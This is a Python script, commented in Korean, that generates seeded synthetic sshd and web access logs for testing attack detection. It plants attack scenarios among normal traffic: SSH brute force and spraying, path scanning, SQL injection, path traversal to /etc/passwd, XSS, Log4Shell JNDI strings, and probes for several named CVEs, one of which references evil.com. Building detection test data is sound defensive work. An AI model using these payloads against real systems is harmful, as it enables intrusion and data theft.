"""
테스트용 로그 생성 (seed 고정)
IP: RFC 5737 문서용 대역 + 사설 대역

출력
  data/auth.log    sshd 인증 로그
  data/access.log  웹 접근 로그 (combined)
"""
import random
from datetime import datetime, timedelta
from pathlib import Path

SEED = 42
BASE = datetime(2026, 12, 1, 0, 0, 0)
HOST = "web01"
OUT = Path(__file__).parent / "data"

rng = random.Random(SEED)

UA_NORMAL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
NORMAL_PATHS = ["/", "/index.html", "/products", "/products/12", "/about", "/notice?page=2",
                "/static/app.js", "/static/style.css", "/images/logo.png", "/api/v1/items"]


def syslog_ts(t: datetime) -> str:
    # syslog: 'Dec  1 03:12:45' (일자는 공백 패딩 2자리)
    return t.strftime("%b ") + f"{t.day:>2}" + t.strftime(" %H:%M:%S")


def clf_ts(t: datetime) -> str:
    return t.strftime("%d/%b/%Y:%H:%M:%S +0900")


auth, web = [], []


def ssh_fail(t, user, ip, invalid=False):
    pid = rng.randint(2000, 9000)
    port = rng.randint(30000, 65000)
    who = f"invalid user {user}" if invalid else user
    auth.append((t, f"{syslog_ts(t)} {HOST} sshd[{pid}]: Failed password for {who} from {ip} port {port} ssh2"))


def ssh_ok(t, user, ip, method="password"):
    pid = rng.randint(2000, 9000)
    port = rng.randint(30000, 65000)
    auth.append((t, f"{syslog_ts(t)} {HOST} sshd[{pid}]: Accepted {method} for {user} from {ip} port {port} ssh2"))


def http(t, ip, method, path, status, size=None, ua=None, ref="-"):
    size = size if size is not None else rng.randint(180, 9000)
    ua = ua or rng.choice(UA_NORMAL)
    web.append((t, f'{ip} - - [{clf_ts(t)}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))


# ---------------------------------------------------------------- 정상 트래픽
# 사내 관리자: 키 기반 SSH 로그인 (정상)
for h in (9, 13, 18):
    ssh_ok(BASE + timedelta(hours=h, minutes=rng.randint(0, 50)), "opsadmin", "10.10.1.15", "publickey")
# 정상 사용자의 오타 1~2회 후 성공 (탐지되면 안 되는 케이스 = 오탐 방지 확인용)
t = BASE + timedelta(hours=10, minutes=5)
ssh_fail(t, "deploy", "10.10.1.22")
ssh_ok(t + timedelta(seconds=9), "deploy", "10.10.1.22")

# 일반 웹 방문자 (하루 동안 분산)
visitors = [f"10.20.{rng.randint(0, 5)}.{rng.randint(2, 250)}" for _ in range(40)] + \
           [f"198.51.100.{rng.randint(100, 200)}" for _ in range(25)]
for _ in range(2400):
    t = BASE + timedelta(seconds=rng.randint(0, 86399))
    ip = rng.choice(visitors)
    path = rng.choice(NORMAL_PATHS)
    status = 200 if rng.random() > 0.03 else 404  # 약간의 정상 404
    http(t, ip, "GET", path, status)
# 정상 로그인 (가끔 비밀번호 오타)
for _ in range(30):
    t = BASE + timedelta(seconds=rng.randint(0, 86399))
    ip = rng.choice(visitors)
    if rng.random() < 0.2:
        http(t, ip, "POST", "/login", 401, 312)
        t += timedelta(seconds=rng.randint(5, 20))
    http(t, ip, "POST", "/login", 302, 0)

# ---------------------------------------------------------------- 공격 시나리오
# [S1] SSH 무차별 대입: 203.0.113.45 → root 계정 고속 반복 (03:12 ~ 약 3분), 실패로 끝남
t = BASE + timedelta(hours=3, minutes=12)
for i in range(120):
    t += timedelta(seconds=rng.uniform(0.8, 2.0))
    ssh_fail(t, "root", "203.0.113.45")

# [S2] 패스워드 스프레이 + 침투 성공: 198.51.100.23 → 여러 계정명 순회, 마지막에 'backup' 계정 로그인 성공
t = BASE + timedelta(hours=4, minutes=40)
users = ["admin", "test", "oracle", "postgres", "ubuntu", "git", "user", "guest", "backup"]
valid = {"backup", "git"}  # 시스템에 실제 존재하는 계정
for rnd in range(3):
    for u in users:
        t += timedelta(seconds=rng.uniform(3, 8))
        if rnd == 2 and u == "backup":
            ssh_ok(t, u, "198.51.100.23")
            break
        ssh_fail(t, u, "198.51.100.23", invalid=(u not in valid))

# [S3] 웹 디렉터리/민감파일 스캐닝: 192.0.2.77 (13:20, 약 1분)
scan_paths = ["/.env", "/.git/config", "/admin", "/admin/login", "/phpmyadmin/", "/wp-login.php",
              "/backup.zip", "/db.sql", "/server-status", "/actuator/env", "/config.php.bak",
              "/.DS_Store", "/api/swagger.json", "/console", "/manager/html", "/.aws/credentials",
              "/install.php", "/test.php", "/old/", "/web.config", "/cgi-bin/", "/debug",
              "/.htpasswd", "/upload/", "/logs/error.log"]
t = BASE + timedelta(hours=13, minutes=20)
scan_ua = "Mozilla/5.0 (compatible; scanner/2.1)"
for p in scan_paths:
    t += timedelta(seconds=rng.uniform(0.5, 2.5))
    status = 200 if p == "/api/swagger.json" else (403 if p in ("/server-status", "/admin") else 404)
    http(t, "192.0.2.77", "GET", p, status, ua=scan_ua)

# [S4] 웹 공격 페이로드: 203.0.113.90 (14:05) - SQLi / 경로 조작 / XSS / JNDI
payloads = [
    ("GET", "/products?id=12%27%20OR%20%271%27%3D%271", 500),
    ("GET", "/products?id=12%20UNION%20SELECT%20username,password%20FROM%20users--", 500),
    ("GET", "/products?id=12;WAITFOR%20DELAY%20%270:0:5%27--", 200),
    ("GET", "/download?file=../../../../etc/passwd", 400),
    ("GET", "/download?file=..%2f..%2f..%2fwindows%2fwin.ini", 400),
    ("GET", "/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E", 200),
    ("GET", "/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", 200),
]
t = BASE + timedelta(hours=14, minutes=5)
for m, p, s in payloads:
    t += timedelta(seconds=rng.uniform(4, 15))
    http(t, "203.0.113.90", m, p, s, ua="python-requests/2.32.3")
t += timedelta(seconds=20)
http(t, "203.0.113.90", "GET", "/", 200, ua="${jndi:ldap://203.0.113.90:1389/a}")

# [S5] 관리자 로그인 무차별 대입 후 성공: 198.51.100.61 (22:30)
t = BASE + timedelta(hours=22, minutes=30)
for i in range(35):
    t += timedelta(seconds=rng.uniform(1.5, 4))
    http(t, "198.51.100.61", "POST", "/login", 401, 312, ua="Mozilla/5.0 (X11; Linux x86_64)")
t += timedelta(seconds=3)
http(t, "198.51.100.61", "POST", "/login", 302, 0, ua="Mozilla/5.0 (X11; Linux x86_64)")
t += timedelta(seconds=2)
http(t, "198.51.100.61", "GET", "/admin/users/export", 200, 48213, ua="Mozilla/5.0 (X11; Linux x86_64)")

# [S6] 해외 대형 사고에 쓰인 공개 취약점 공격 시도 (자동화 스캐너가 여러 IP에서 산발적으로 시도)
#   대부분은 해당 제품이 없어 404, Apache 경로 조작 1건만 200 (실제 파일 노출 의심 케이스)
cve_attempts = [
    ("192.0.2.140", 1, 15, "GET", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd", 200, 1834, "curl/8.5.0"),          # CVE-2021-41773 Apache
    ("192.0.2.140", 1, 16, "GET", "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd", 403, 199, "curl/8.5.0"),       # CVE-2021-41773 Apache
    ("203.0.113.150", 6, 2, "GET", "/vpn/../vpns/cfg/smb.conf", 404, 196, "Mozilla/5.0"),                        # CVE-2019-19781 Citrix
    ("203.0.113.150", 6, 3, "POST", "/mgmt/tm/util/bash", 404, 196, "Mozilla/5.0"),                              # CVE-2022-1388 F5 BIG-IP
    ("198.51.100.77", 9, 41, "GET", "/autodiscover/autodiscover.json?@evil.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@evil.com", 404, 196, "Mozilla/5.0 zgrab/0.x"),  # CVE-2021-34473 ProxyShell
    ("198.51.100.77", 9, 42, "GET", "/moveitisapi/moveitisapi.dll?action=m2", 404, 196, "Mozilla/5.0 zgrab/0.x"),  # CVE-2023-34362 MOVEit
    ("198.51.100.77", 9, 42, "GET", "/human2.aspx", 404, 196, "Mozilla/5.0 zgrab/0.x"),                           # MOVEit 웹셸 경로
    ("192.0.2.201", 16, 30, "GET", "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/", 404, 196, "python-requests/2.31.0"),  # CVE-2022-26134 Confluence
    ("192.0.2.201", 16, 31, "POST", "/index?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di", 404, 196, "python-requests/2.31.0"),  # CVE-2022-22965 Spring4Shell
    ("192.0.2.201", 16, 32, "GET", "/", 200, 5120, "${jndi:ldap://192.0.2.201:1389/Exploit}"),                  # CVE-2021-44228 Log4Shell
]
for ip, hh, mm, m, p, s, size, ua in cve_attempts:
    http(BASE + timedelta(hours=hh, minutes=mm, seconds=rng.randint(0, 59)), ip, m, p, s, size, ua=ua)

# ---------------------------------------------------------------- 저장
OUT.mkdir(exist_ok=True)
for name, rows in (("auth.log", auth), ("access.log", web)):
    rows.sort(key=lambda r: r[0])
    (OUT / name).write_text("\n".join(line for _, line in rows) + "\n", encoding="utf-8")
    print(f"{name}: {len(rows)} lines")
